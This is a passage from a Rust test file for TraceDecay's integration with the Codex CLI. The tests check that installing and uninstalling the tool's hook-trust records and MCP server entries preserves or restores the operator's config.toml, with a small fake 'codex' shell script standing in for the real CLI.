    assert_eq!(
        std::fs::read_to_string(&config_path).unwrap(),
        "plugins = \"corrupt\"\n"
    );
}

/// Hook trust edits only TraceDecay's `[hooks.state]` records: the operator's
/// comments, spacing, key order and inline tables survive install, a repeat
/// sync is byte-stable, and deactivation restores the original bytes.
#[test]
fn hook_trust_install_and_uninstall_restore_operator_config_bytes() {
    let home = tempfile::tempdir().unwrap();
    install_codex_personal_bootstrap(home.path(), TEST_BIN).unwrap();
    let config_path = codex_config_path(home.path());
    std::fs::create_dir_all(config_path.parent().unwrap()).unwrap();
    let original = "# operator header\n\
zeta   =   \"last-alphabetically\"   # inline note\n\
model = 'o4-mini'\n\
sandbox = { mode = \"workspace-write\",   network = false }\n\
\n\
[hooks.state]\n\
[hooks.state.\"other@plugin:hooks/hooks.json:session_start:0:0\"]\n\
trusted_hash = \"sha256:foreign\"\n\
\n\
# servers below\n\
[mcp_servers.foreign]\n\
args = [ \"--stdio\" ]\n\
command = \"foreign-bin\"";
    std::fs::write(&config_path, original).unwrap();

    sync_codex_hook_trust(home.path(), TEST_BIN).unwrap();
    let installed = std::fs::read_to_string(&config_path).unwrap();
    let config = load_toml_file(&config_path).unwrap();
    assert_eq!(
        codex_plugin_hook_trust_state(&config, &managed_entries(TEST_BIN)),
        CodexHookTrustState::Trusted
    );
    for line in original.lines() {
        assert!(
            installed.lines().any(|installed| installed == line),
            "install rewrote operator line {line:?}:\n{installed}"
        );
    }

    sync_codex_hook_trust(home.path(), TEST_BIN).unwrap();
    assert_eq!(std::fs::read_to_string(&config_path).unwrap(), installed);

    CodexIntegration
        .deactivate_deployed_host_registration(&install_ctx(home.path()))
        .unwrap();
    assert_eq!(std::fs::read_to_string(&config_path).unwrap(), original);
}

/// A config TraceDecay created only to hold hook trust is removed again.
#[test]
fn hook_trust_uninstall_removes_a_config_it_created() {
    let home = tempfile::tempdir().unwrap();
    install_codex_personal_bootstrap(home.path(), TEST_BIN).unwrap();
    let config_path = codex_config_path(home.path());

    crate::agents::recorded_install_then_uninstall(
        home.path(),
        || sync_codex_hook_trust(home.path(), TEST_BIN),
        || {
            assert!(config_path.exists());
            CodexIntegration.deactivate_deployed_host_registration(&install_ctx(home.path()))
        },
    );
    assert!(!config_path.exists());
}

/// A fake `codex` that logs its argv and whose registry commands only ever
/// drop the `[mcp_servers.tracedecay]` table.
#[cfg(unix)]
fn install_table_scoped_codex_cli(
    dir: &Path,
) -> tracedecay_runtime_core::config::HostProgramSearchPathGuard {
    let log = dir.join("invocations.log");
    write_executable_script(
        &dir.join("codex"),
        format!(
            r#"#!/bin/sh
printf '%s\n' "$*" >> '{log}'
config="$HOME/.codex/config.toml"
/usr/bin/awk '/^\[/ {{ owned = ($0 == "[mcp_servers.tracedecay]") }} !owned' "$config" > "$config.next"
/bin/mv "$config.next" "$config"
exit 0
"#,
            log = log.display()
        ),
    )
    .unwrap();
    tracedecay_runtime_core::config::HostProgramSearchPathGuard::set(dir)
}

#[cfg(unix)]
const STANDALONE_SERVERS: &str = "\n[mcp_servers.other]\ncommand = \"other\"\n\n\
                                  [mcp_servers.tracedecay]\ncommand = \"/usr/local/bin/tracedecay\"\n\
                                  args = [\"serve\"]\n";

#[cfg(unix)]
fn mcp_server_names(home: &Path) -> Vec<String> {
    load_toml_file(&codex_config_path(home)).unwrap()["mcp_servers"]
        .as_table()
        .unwrap()
        .keys()
        .cloned()
        .collect()
}

/// A plugin-bearing install over an MCP-only one leaves the plugin's server
/// as the only tracedecay server. Core alone ships no MCP route, so it keeps
/// the standalone server.
#[cfg(unix)]
#[test]
fn plugin_bearing_activation_retires_the_standalone_server() {
    let home = tempfile::tempdir().unwrap();
    let cli_dir = tempfile::tempdir().unwrap();
    let _codex_cli = install_table_scoped_codex_cli(cli_dir.path());
    write_exact_native_activation(home.path(), TEST_BIN);
    let config_path = codex_config_path(home.path());
    let mut config = std::fs::read_to_string(&config_path).unwrap();
    config.push_str(STANDALONE_SERVERS);
    std::fs::write(&config_path, config).unwrap();

    CodexIntegration
        .activate_deployed_host_component_registration(
            &[HostComponentV1::Core],
            &install_ctx(home.path()),
        )
        .unwrap();
    assert_eq!(mcp_server_names(home.path()), ["other", "tracedecay"]);

    CodexIntegration
        .activate_deployed_host_component_registration(
            &[HostComponentV1::Core, HostComponentV1::ContextMcp],
            &install_ctx(home.path()),
        )
        .unwrap();

    assert_eq!(mcp_server_names(home.path()), ["other"]);
    assert_eq!(
        std::fs::read_to_string(cli_dir.path().join("invocations.log")).unwrap(),
        "mcp remove tracedecay\n"
    );
    assert!(
        codex_plugin_activation_state(
            &tracedecay_runtime_core::config::ProfileRoot::under_home(home.path()),
            home.path(),
            Some((TEST_BIN, &ServeArgs::default()))
        )
        .unwrap()
    );
}

/// A plugin-bearing uninstall over an MCP-only install removes the standalone
/// server too, so no TraceDecay registration residue survives it.
#[cfg(unix)]
#[test]
fn plugin_bearing_deactivation_leaves_no_standalone_residue() {
    let home = tempfile::tempdir().unwrap();
    let cli_dir = tempfile::tempdir().unwrap();
    let _codex_cli = install_table_scoped_codex_cli(cli_dir.path());
    install_codex_personal_bootstrap(home.path(), TEST_BIN).unwrap();
    let config_path = codex_config_path(home.path());
    std::fs::create_dir_all(config_path.parent().unwrap()).unwrap();
    std::fs::write(&config_path, STANDALONE_SERVERS).unwrap();

    CodexIntegration
        .deactivate_deployed_host_component_registration(
            &[HostComponentV1::Core, HostComponentV1::ContextMcp],
            &install_ctx(home.path()),
        )
        .unwrap();

    assert_eq!(mcp_server_names(home.path()), ["other"]);
    assert_eq!(codex_registration_residue(home.path()), Ok(false));
}
